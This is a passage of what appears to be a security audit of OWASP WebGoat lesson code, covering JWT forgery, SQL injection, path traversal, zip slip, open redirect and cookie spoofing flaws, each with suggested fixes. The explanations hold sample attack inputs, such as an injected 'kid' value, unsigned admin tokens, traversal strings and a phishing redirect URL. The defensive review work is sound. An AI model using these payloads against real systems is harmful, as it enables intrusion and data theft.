- **Explanation**: The endpoint takes an attacker-controlled `userId` path variable and constructs a `UserProfile` directly from it without verifying that the authenticated user owns or is authorized to view that profile. Any authenticated user (here, session value `idor-authenticated-as == "tom"`) can request another user's profile by iterating/guessing IDs — e.g., `GET /IDOR/profile/2342388` — and the profile contents are returned in the response. This is a classic IDOR/broken object-level authorization flaw allowing unauthorized disclosure of other users' data. Note: this appears to be an intentionally vulnerable lesson endpoint (WebGoat training exercise), but as written the code exhibits a genuine, exploitable broken access control weakness; a real implementation must enforce an ownership/authorization check server-side before returning the object.

_No other vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [HIGH] Hardcoded JWT signing key and user password in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45-46`
- **CWE**: CWE-798
- **Evidence**:
```java
public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The HMAC signing key used to issue and verify all access tokens is hardcoded and shipped with the application. Anyone with access to the source code (or the compiled artifact, or the public WebGoat repository) can extract `JWT_PASSWORD` and forge arbitrarily signed JWTs for any user (e.g., a token with `user=Tom` or `admin=true`). The hardcoded login password additionally allows authentication as the user `Jerry` to obtain legitimate tokens. Keys and credentials must be provisioned per-deployment via a secret store, not embedded in code.

### [HIGH] JWT signature verification bypass — unsigned (`alg: none`) tokens accepted
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:91-98`
- **CWE**: CWE-347
- **Evidence**:
```java
Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(token.replace("Bearer ", ""));
Claims claims = (Claims) jwt.getBody();
String user = (String) claims.get("user");
if ("Tom".equals(user)) {
  if ("none".equals(jwt.getHeader().get("alg"))) {
    return ok(success(this).feedback("jwt-refresh-alg-none").build());
```
- **Explanation**: The jjwt version in use parses and accepts tokens with `alg: none` even though a signing key was configured — an unsigned, attacker-crafted token is processed as fully trusted. An attacker submits `Authorization: Bearer eyJhbGciOiJub25lIi...` with body `{"user":"Tom"}` and no signature; the parser does not reject it, the `user` claim matches, and the checkout succeeds. This is improper verification of a cryptographic signature (the same flaw in `newToken` at line 121 lets the attacker forge the identity used for token refresh). Upgrade jjwt to a version that rejects `none` when a key is set, and explicitly whitelist allowed algorithms.

### [MEDIUM] Expired access tokens are accepted by the refresh endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:124-127`
- **CWE**: CWE-613
- **Evidence**:
```java
} catch (ExpiredJwtException e) {
  user = (String) e.getClaims().get("user");
  refreshToken = (String) json.get("refresh_token");
}
```
- **Explanation**: When token validation fails due to expiry, the code recovers the claims from the exception and continues processing as if the token were valid. An expired (or otherwise stale, e.g., revoked) access token still authorizes issuance of brand-new access tokens. An attacker who captures an old expired token and a refresh token can keep minting fresh access tokens indefinitely, defeating the purpose of short-lived access tokens. The identity used for refresh should come from the refresh-token store, not from claims of an expired token.

### [MEDIUM] Refresh tokens are not bound to the authenticated user
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:131-133`
- **CWE**: CWE-284
- **Evidence**:
```java
} else if (validRefreshTokens.contains(refreshToken)) {
  validRefreshTokens.remove(refreshToken);
  return ok(createNewTokens(user));
```
- **Explanation**: The refresh token is stored in a flat global list with no association to the user it was issued for. The `user` identity is taken from the (attacker-controllable, see the `alg: none` issue) Authorization header token. An attacker who obtains any single valid refresh token (e.g., their own low-privilege one, or one leaked from another session) can present it together with a forged token claiming `user=Tom` and receive a fresh, validly-signed access token for Tom — a privilege escalation that then passes the `checkout` authorization check. Refresh tokens must be persisted per-user/session and the identity re-derived server-side from that binding.

### [LOW] Refresh tokens generated with a non-cryptographic PRNG
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:76`
- **CWE**: CWE-338
- **Evidence**:
```java
String refreshToken = RandomStringUtils.randomAlphabetic(20);
```
- **Explanation**: `RandomStringUtils.randomAlphabetic` is backed by `java.util.Random`, which is not cryptographically secure and, when seeded from time, can have predictable output. Bearer refresh tokens are the sole bearer credential for minting new access tokens, so they must be generated with `SecureRandom` (e.g., `RandomStringUtils.secure()` or `SecureRandom`-based generation) with sufficient entropy.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [HIGH] Weak, hardcoded JWT signing secret derived from a small dictionary
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34-38`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```java
public static final String[] SECRETS = {
  "victory", "business", "available", "shipping", "washington"
};
public static final String JWT_SECRET =
    TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: The HMAC-SHA256 signing key used to issue and verify tokens is one of only five hardcoded English words, Base64-encoded. The entire keyspace is trivially brute-forceable: an attacker takes any token issued by `/JWT/secret/gettoken`, tries the Base64 encodings of the five candidate words (or a common password wordlist) offline, recovers the secret, and then forges a token with `"username": "WebGoat"` that passes the check in `login()` (line 70), achieving full authentication bypass / privilege impersonation. Because `JWT_SECRET` is a compile-time constant shared by all instances, a secret recovered once works against every deployment of this application.

### [MEDIUM] Non-cryptographic `Random` used to select the signing secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:38`
- **CWE**: CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```java
TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)])
```
- **Explanation**: `java.util.Random` is a predictable PRNG seeded with nanotime. Combined with the tiny 5-element `SECRETS` array, the selected secret is guessable with negligible effort (and predictable across restarts with known seed ranges), so tokens can be forged without even observing a legitimately issued token first. Security-relevant key material must never be selected with `java.util.Random`; this compounds the hardcoded-secret weakness above.

### [LOW] Reflection of raw parser exception messages to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:77`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```java
} catch (Exception e) {
  return failed(this).feedback("jwt-invalid-token").output(e.getMessage()).build();
}
```
- **Explanation**: The raw exception message from the JWT parser (e.g., signature-mismatch details, algorithm/claim parsing internals from `io.jsonwebtoken`) is returned verbatim in the HTTP response. This gives attackers an oracle revealing exactly how token parsing and signature verification fail, facilitating token-forging attempts and leaking library/implementation details that should remain server-side.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [CRITICAL] Unsigned JWTs accepted — `parse()` used instead of `parseClaimsJws()`
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java`:141 (also 177, 200)
- **CWE**: CWE-347
- **Evidence**:
```
Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(accessToken);
Claims claims = (Claims) jwt.getBody();
```
- **Explanation**: `Jwts.parser().setSigningKey(...).parse(...)` (jjwt) accepts compact tokens consisting of only two segments (header.payload, no signature) and returns them without performing any signature verification — signature checking only happens for three-segment JWS input. An attacker therefore crafts a token such as `{"alg":"none"}.{"admin":"true","user":"Tom"}` (base64url-encoded, no signature) and it is accepted by `getVotes`, `vote`, and — most importantly — `resetVotes`, where `claims.get("admin")` is trusted to authorize a privileged reset action. Complete authentication/authorization bypass: any unauthenticated user can forge an admin token and invoke the admin-only `POST /JWT/votings` reset endpoint. Using `parseClaimsJws(accessToken)` would enforce signature verification and reject unsigned tokens.

### [HIGH] Hardcoded, weak (dictionary-word) JWT signing secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java`:56
- **CWE**: CWE-798
- **Evidence**:
```
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
- **Explanation**: The HS512 signing key is a hardcoded constant that is merely Base64-encoding of the dictionary word "victory". It is trivially extracted from the source (it is a `public static final` field) or brute-forced offline from a captured token, since HS512 verification only requires knowing this shared secret. With the key, an attacker can mint arbitrary tokens, including `admin=true`, and exercise the privileged `resetVotes` functionality for any user. Secrets must be generated randomly per deployment and loaded from configuration/secret storage, not embedded in code.

### [MEDIUM] User validation via substring containment allows unauthorized identities
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java`:111 (also 144, 180)
- **CWE**: CWE-863
- **Evidence**:
```
private static String validUsers = "TomJerrySylvester";
...
if (validUsers.contains(user)) {
```
- **Explanation**: `String.contains()` performs substring matching, not identity comparison. Any username that is a substring of `"TomJerrySylvester"` — e.g. `om`, `JerryS`, `e`, or even an effectively empty value — is accepted at login and issued a signed token, and the same flawed check in `getVotes`/`vote` grants the `UserView` serialization and voting rights to such forged identities. An attacker logs in with `user=om` and receives a valid token for a user that does not exist, bypassing the intended allow-list of Tom, Jerry, and Sylvester. An exact, case-sensitive equality check against a set of valid users is required.

### [MEDIUM] Session tokens never expire and no expiration is enforced
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java`:112
- **CWE**: CWE-613
- **Evidence**:
```
Claims claims = Jwts.claims().setIssuedAt(Date.from(Instant.now().plus(Duration.ofDays(10))));
claims.put("admin", "false");
claims.put("user", user);
```
- **Explanation**: The issued token contains only an `iat` claim (set 10 days in the future) and no `exp`/`nbf`; the parsers on lines 141/177/200 likewise do not require or validate an expiration. Consequently a stolen `access_token` cookie remains valid forever — there is no server-side session or revocation — so a leaked token (e.g., via XSS, since the cookie is also not `HttpOnly`) grants permanent access to voting and, once combined with the forged `admin` claim, to the reset functionality.

### [LOW] Session cookie set without HttpOnly/Secure attributes
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java`:120
- **CWE**: CWE-1004
- **Evidence**:
```
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The `access_token` cookie carrying the bearer JWT is added without `setHttpOnly(true)` or `setSecure(true)`. Any XSS in the application can read the token via `document.cookie` and reuse it (indefinitely, per the missing expiration above), and the token may also be transmitted over plaintext HTTP. Set `HttpOnly`, `Secure`, and a restrictive `SameSite` policy on the cookie.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [HIGH] SQL Injection in JWT `kid` header lookup
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```java
final String kid = (String) header.get("kid");
try (var connection = dataSource.getConnection()) {
  ResultSet rs =
      connection
          .createStatement()
          .executeQuery(
              "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` claim is taken directly from the attacker-supplied JWT header (the `token` request parameter) and concatenated into a SQL query without any parameterization or validation. An attacker crafts a JWT whose header contains e.g. `kid: "x' UNION SELECT 'base64-encoded-secret' --"` (or a `kid` that makes the query return an attacker-chosen key value), causing `resolveSigningKeyBytes` to return a key the attacker knows. The attacker then signs the token with that key and sets `username: "Tom"`, producing a validly signed token that passes verification at line 86 and grants the privileged outcome. Depending on the database, stacked queries or error-based injection may also be possible. Impact: complete bypass of JWT signature verification / authentication for this endpoint.

### [LOW] SQL error message disclosed to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:88`
- **CWE**: CWE-209
- **Evidence**:
```java
if (errorMessage[0] != null) {
  return failed(this).output(errorMessage[0]).build();
}
```
- **Explanation**: The raw `SQLException` message from the injected query is returned in the HTTP response, leaking database details (schema names, SQL syntax, database type) that help an attacker refine SQL injection payloads against the `kid` parameter.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [MEDIUM] Sensitive credential written to application logs in plaintext
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31-33`
- **CWE**: CWE-532 (Insertion of Sensitive Information into Log File)
- **Evidence**:
```java
public LogBleedingTask() {
    this.password = UUID.randomUUID().toString();
    log.info(
        "Password for Admin: {}",
        Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
}
```
- **Explanation**: The admin password generated in the constructor is written to the application log at INFO level. Although it is Base64-encoded, Base64 is trivially reversible and provides no confidentiality — anyone who can read the application's log files (log aggregation systems, shared log storage, support staff, an attacker who achieved partial file read/local access) can decode the value and obtain the admin credential accepted by the `/LogSpoofing/log-bleeding` endpoint, leading to authentication bypass for the admin account. Credentials should never be logged, even encoded; if correlation IDs are needed, log a salted hash instead.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [LOW] Log injection / HTML injection via unsanitized user input (log spoofing)
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:27-32`
- **CWE**: CWE-117
- **Evidence**:
```java
username = username.replace("\n", "<br/>");
if (username.contains("<p>") || username.contains("<div>")) {
  return failed(this).output("Try to think of something simple ").build();
}
if (username.indexOf("<br/>") < username.indexOf("admin")) {
  return success(this).output(username).build();
}
```
- **Explanation**: User-controlled input is accepted and only superficially sanitized: raw newline characters are converted to `<br/>` instead of being neutralized/encoded, and only the `<p>` and `<div>` tags are blacklisted. Any other HTML/markup (e.g. `<script>`, `<img onerror=...>`, fake log entries) passes through and is reflected in the result output that the application renders in its log-viewing UI. An attacker can inject forged log lines (e.g. `INFO: User admin logged in successfully` after a `<br/>` break) or markup that executes/renders in the log viewer, misleading administrators who audit the logs (log forging) and potentially achieving HTML/Script injection in the log display context. The blacklist approach (`<p>`/`<div>` only) is trivially bypassed and does not constitute proper output encoding for the log sink.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [HIGH] Password hashed with fast SHA-256 and a static, predictable salt
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:31-38`
- **CWE**: CWE-916 (CWE-759/760 also apply — static, predictable salt)
- **Evidence**:
```java
MessageDigest md = MessageDigest.getInstance("SHA-256");
// salting is good, but static & too predictable ... short too for a salt
String salted = password + passwordSalt + username;
byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
return Base64.getEncoder().encodeToString(hash);
```
- **Explanation**: The user's plaintext password is hashed with a single unsalted-strength SHA-256 digest using a *static* salt value (`passwordSalt`) that is shared across all users and passed in as a predictable parameter. SHA-256 is a fast general-purpose hash and is not a password hashing algorithm; an attacker who obtains the generated `userHash` values (this class exists specifically to expose user attributes to admins, so these hashes are surfaced through the application) can brute-force or rainbow-table the passwords at billions of guesses per second, since the salt is identical/derivable for every user and adds no per-user entropy. The correct fix is a dedicated password hashing KDF such as bcrypt, scrypt, Argon2, or PBKDF2 with a unique random per-user salt and appropriate work factor. Additionally, deriving and storing a password-derived hash in a display object risks leaking credential material into responses/logs if the object is ever serialized.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Missing authorization on user listing endpoint exposes all users' password data
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:50-59`
- **CWE**: CWE-862 (Missing Authorization) / CWE-200 (Exposure of Sensitive Information)
- **Evidence**:
```java
  @GetMapping(
      path = {"access-control/users"},
      consumes = "application/json")
  @ResponseBody
  public ResponseEntity<List<DisplayUser>> usersService() {
    return ResponseEntity.ok(
        userRepository.findAllUsers().stream()
            .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
            .collect(Collectors.toList()));
  }
```
- **Explanation**: The JSON endpoint `GET /access-control/users` returns every user in the repository wrapped in `DisplayUser` objects without any authentication/authorization check (unlike `usersFixed`, which verifies `currentUser.isAdmin()`). `DisplayUser` is constructed with the password salt, meaning the response exposes other users' (including administrators') password hash material to any authenticated user. An attacker can retrieve the admin's password hash + salt and crack it offline to escalate to admin privileges.

### [HIGH] Missing function-level access control on user creation endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:76-84`
- **CWE**: CWE-862 (Missing Authorization)
- **Evidence**:
```java
  @PostMapping(
      path = {"access-control/users", "access-control/users-admin-fix"},
      consumes = "application/json",
      produces = "application/json")
  @ResponseBody
  public User addUser(@RequestBody User newUser) {
    try {
      userRepository.save(newUser);
```
- **Explanation**: The `POST` handler is mapped to both `/access-control/users` and `/access-control/users-admin-fix` but performs no role check whatsoever — there is no verification that the caller is an administrator (contrast with the `GET .../users-admin-fix` handler, which does check `isAdmin()`). Any authenticated (or possibly anonymous, depending on global config) user can submit an arbitrary `User` JSON body, e.g. `{"username":"hacker","password":"x","admin":true}`, and create a new account with admin privileges. This is a direct vertical privilege escalation (broken access control on a sensitive administrative function).

### [LOW] Hardcoded password salt constants used for password hashing
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:43,57,70`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```java
      displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
```
- **Explanation**: Static imports `PASSWORD_SALT_ADMIN` and `PASSWORD_SALT_SIMPLE` (defined in `MissingFunctionAC`) are compile-time constants used as password salts. Hard-coded salts are identical across builds and deployments, enabling precomputation of rainbow tables against all users' hashes and making the exposed hashes (see the listing endpoint above) far easier to crack. Salts should be randomly generated per user and stored alongside the hash, not embedded in source code.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [MEDIUM] Unvalidated open redirect via user-supplied URL parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:19-21`
- **CWE**: CWE-601
- **Evidence**:
```java
@GetMapping("/OpenRedirect/realRedirect")
public ModelAndView real(@RequestParam("url") String url) {
  // Intentionally vulnerable: no validation
  return new ModelAndView("redirect:" + url);
}
```
- **Explanation**: The `url` request parameter is concatenated directly into the Spring `redirect:` view name with no validation against an allowlist of trusted destinations. An attacker can craft a link such as `/OpenRedirect/realRedirect?url=https://evil.example.com/phish` (or `//evil.example.com`, or `https://trusted.example.com@evil.example.com/`) and distribute it to victims. Because the redirect originates from the trusted application domain, victims and automated defenses are more likely to trust it, enabling phishing, credential harvesting, and abuse of the application's domain reputation in OAuth/social-login flows where redirects are used as return URLs. The code comment indicates this is intentional (a deliberately vulnerable lesson endpoint in WebGoat), but as written the endpoint is an exploitable open redirect; a real deployment should validate the target against an allowlist of permitted hosts/paths before redirecting.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [HIGH] Path traversal in uploaded file name allows arbitrary file write
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51-53`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: `fullName` is fully attacker-controlled and is passed unsanitized as the child of `new File(uploadDirectory, ...)`. A value such as `../../../../etc/passwd` (or on Windows `..\..\webapps\app\shell.jsp`) resolves outside the intended upload directory, letting the attacker create or overwrite arbitrary files with the contents of the uploaded multipart file with the privileges of the application. This can lead to overwriting configuration files, dropping web shell files into servable directories, or corrupting critical system files. The code only *detects* the traversal afterwards (via `attemptWasMade`) — by that point the file has already been written outside the sandbox.

### [HIGH] Path traversal in username allows arbitrary directory deletion and creation
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:70-74`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
if (uploadDirectory.exists()) {
  FileSystemUtils.deleteRecursively(uploadDirectory);
}
Files.createDirectories(uploadDirectory.toPath());
```
- **Explanation**: `username` is concatenated into the directory path without validation. A username like `../../<target>` makes `uploadDirectory` resolve to an arbitrary location. Because the code first calls `FileSystemUtils.deleteRecursively(uploadDirectory)` and then `Files.createDirectories(...)`, an attacker can cause **recursive deletion of any directory** the application user can reach (e.g., wiping the WebGoat home, plugin or database directories — denial of service and data destruction), and also create arbitrary directories outside the intended base path.

### [MEDIUM] Arbitrary file disclosure: wrong file read from directory listing
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:107-113`
- **CWE**: CWE-200
- **Evidence**:
```java
return Arrays.stream(profileDirectoryFiles)
    .filter(file -> FilenameUtils.isExtension(file.getName(), List.of("jpg", "png")))
    .findFirst()
    .map(
        file -> {
          try (var inputStream = new FileInputStream(profileDirectoryFiles[0])) {
            return Base64.getEncoder().encode(FileCopyUtils.copyToByteArray(inputStream));
```
- **Explanation**: The stream filters files by image extension, but the lambda reads `profileDirectoryFiles[0]` instead of the filtered `file`. `File.listFiles()` order is not guaranteed, so if a directory contains any `.jpg`/`.png` file, the *first* entry in the listing — which can be any file, e.g. a secrets/config file — is read and returned Base64-encoded to the client. Combined with the traversal in `username` (line 103: `new File(this.webGoatHomeDirectory, "/PathTraversal/" + username)`), an attacker can point `profilePictureDirectory` at any directory containing at least one image and have an arbitrary co-located file's contents exfiltrated through the profile picture endpoint.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [HIGH] Incomplete path traversal sanitization — single-pass `replace("../", "")` is bypassable
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-23
- **Evidence**:
```java
return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The sanitization strips the literal sequence `../` exactly once, non-recursively. An attacker can craft a `fullNameFix` parameter that reconstitutes traversal sequences after the single replacement pass, e.g. `....//` → after removal of the inner `../` becomes `..//` (still traversable), or use URL-encoded variants such as `.%2e/` or `..%2f` if the value is decoded downstream before being joined to the file path in `ProfileUploadBase.execute`. This allows writing the uploaded file outside the intended profile directory (e.g. `../../webgoat/...`), overwriting arbitrary files writable by the application user. Since the endpoint accepts any content type (`consumes = ALL_VALUE`) and the file name is attacker-controlled via `fullNameFix`, this is a real, exploitable relative path traversal (arbitrary file write), not just a theoretical weakness. A robust fix would canonicalize the resulting path (`Path.normalize()`) and verify it stays within the intended base directory, rather than filtering input strings.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path traversal in picture retrieval bypassed by URL-encoded input
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:93-101`
- **CWE**: CWE-22
- **Evidence**:
```java
var queryParams = request.getQueryString();
if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
  return ResponseEntity.badRequest()
      .body("Illegal characters are not allowed in the query params");
}
try {
  var id = request.getParameter("id");
  var catPicture =
      new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The blacklist is applied to the *raw* query string, which is still URL-encoded, while `request.getParameter("id")` returns the *decoded* value. An attacker sends `GET /PathTraversal/random-picture?id=%2e%2e%2fpath-traversal-secret` — the raw query string contains neither `..` nor `/`, so the guard passes, but after decoding `id` becomes `../path-traversal-secret` and `new File(catPicturesDirectory, id + ".jpg")` resolves outside the intended directory. This allows reading arbitrary `*.jpg` files anywhere on the filesystem reachable via traversal (including the secret file two directories up), and on Windows a backslash (`..\`) variant bypasses the check entirely even without encoding. The fix must validate the decoded parameter and canonicalize the resolved path (e.g., verify it starts with the base directory), not reject patterns on the raw query string.

### [MEDIUM] Arbitrary directory listing disclosed on file-not-found
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:114-118`
- **CWE**: CWE-200
- **Evidence**:
```java
return ResponseEntity.status(HttpStatus.NOT_FOUND)
    .location(new URI("/PathTraversal/random-picture?id=" + catPicture.getName()))
    .body(
        StringUtils.arrayToCommaDelimitedString(catPicture.getParentFile().listFiles())
            .getBytes());
```
- **Explanation**: When the requested file does not exist, the endpoint returns the contents of the *parent directory of the attacker-controlled path*. Combined with the traversal bypass above (e.g., `id=%2e%2e%2f%2e%2e%2f%2e%2e`), an attacker can enumerate directory contents anywhere on the server the process can read, discovering file names of sensitive files (configuration, other users' uploads, keys) to target for exfiltration. The response also echoes the attacker-supplied `id` into the `Location` header, so the traversal payload is reflected back to the client.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [HIGH] Zip Slip — path traversal via unvalidated ZIP entry names
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79-81`
- **CWE**: CWE-22 (also CWE-409)
- **Evidence**:
```java
ZipEntry e = entries.nextElement();
File f = new File(tmpZipDirectory.toFile(), e.getName());
InputStream is = zip.getInputStream(e);
Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
```
- **Explanation**: The ZIP entry name (`e.getName()`) is fully attacker-controlled and is concatenated into the destination path without any validation or canonicalization. A malicious archive containing an entry named `../../../../../../etc/passwd` (or, on Windows, `..\\..\\webgoat.bat`, or an absolute path like `/tmp/evil.sh`) causes `Files.copy(..., REPLACE_EXISTING)` to write outside `tmpZipDirectory`, overwriting arbitrary files writable by the application user. Since `REPLACE_EXISTING` is used, an attacker can clobber configuration files, cron jobs, or application resources to achieve remote code execution. The fix is to canonicalize the target path and verify it starts with the extraction directory (e.g., `f.getCanonicalPath().startsWith(tmpZipDirectory.toFile().getCanonicalPath() + File.separator)`) or use a safe extraction library (e.g., `ZipSecureFile` from POI, commons-compress with name validation).

### [MEDIUM] Path traversal via attacker-controlled upload filename
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:72-73`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadedZipFile = tmpZipDirectory.resolve(file.getOriginalFilename());
FileCopyUtils.copy(file.getBytes(), uploadedZipFile.toFile());
```
- **Explanation**: `file.getOriginalFilename()` comes from the multipart request header and is attacker-controlled. `Path.resolve()` with a parameter containing `../` segments (e.g., `../../../../tmp/pwned.zip`) resolves outside the temporary directory, so the raw uploaded bytes are written to an arbitrary filesystem location before any ZIP processing occurs. Note that `resolve()` with an absolute path (e.g., `/tmp/pwned.zip`) also discards the base directory entirely. This allows writing attacker-controlled content to arbitrary paths writable by the server process. The filename should be sanitized to a bare name (e.g., `Paths.get(filename).getFileName()` plus canonical-path containment check) or replaced with a server-generated random name.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [HIGH] Forgeable authentication cookie with no integrity protection (weak reversible encoding)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:87-97`
- **CWE**: CWE-565 (Reliance on Cookies without Validation and Integrity Checking) / CWE-347
- **Evidence**:
```java
private AttackResult cookieLoginFlow(String cookieValue) {
  String cookieUsername;
  try {
    cookieUsername = EncDec.decode(cookieValue).toLowerCase();
  } catch (Exception e) {
    // for providing some instructive guidance, we won't return 4xx error here
    return failed(this).output(e.getMessage()).build();
  }
  if (users.containsKey(cookieUsername)) {
    if (cookieUsername.equals(ATTACK_USERNAME)) {
      return success(this).build();
    }
```
- **Explanation**: The application authenticates the user solely based on the value of the `spoof_auth` cookie. The cookie value is produced by `EncDec.encode(username)` (line 73), which is a deterministic, reversible encoding of the username with no secret key and no MAC/signature. Any attacker who knows (or can guess) the encoding scheme — or who has observed their own cookie for a known user, since the cookie value is even echoed back to the client at line 80 — can compute the encoded value for an arbitrary username such as `tom` and set `spoof_auth` themselves. `cookieLoginFlow` then decodes it, finds `tom` in the user map, and grants the elevated session (line 96-97) without any password or server-side session validation. This is a complete authentication bypass / privilege escalation for any user in the map, including the privileged `tom` account.

### [LOW] Hardcoded credentials in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:37-38`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```java
private static final Map<String, String> users =
    Map.of("webgoat", "webgoat", "admin", "admin", ATTACK_USERNAME, "apasswordfortom");
```
- **Explanation**: Usernames and plaintext passwords are hardcoded in the source, including the `admin` account. Anyone with access to the source code or the compiled artifact (e.g., by decompiling the JAR) obtains valid credentials for all accounts, enabling direct authentication via the credentials login flow. Credentials should be stored hashed in an external credential store.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [HIGH] Cookie values protected with reversible, keyless home-rolled encoding allowing forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20-40`
- **CWE**: CWE-327
- **Evidence**:
```java
private static final String SALT = RandomStringUtils.randomAlphabetic(10);
...
String encoded = value.toLowerCase() + SALT;
encoded = revert(encoded);
encoded = hexEncode(encoded);
return base64Encode(encoded);
...
decoded = revert(decoded);
return decoded.substring(0, decoded.length() - SALT.length());
```
- **Explanation**: The "encoding" is a fully reversible transformation (lowercase → append salt → reverse → hex → Base64) with no secret key and no MAC. Any attacker can trivially decode a token, and worse, the static 10-character alphabetic `SALT` is embedded in every produced token: given one legitimately issued cookie for a known value, the attacker recovers `value + SALT` after base64-decoding, hex-decoding, and reversing, thereby learning the salt itself. With the salt in hand they can forge tokens for arbitrary values (e.g., impersonate another user by crafting a cookie for a different username), defeating whatever integrity/authentication the cookie encoding is meant to provide. This is a classic case of using obfuscation in place of a keyed cryptographic primitive (HMAC/signature); it should be replaced with an HMAC over the value using a server-side secret key.

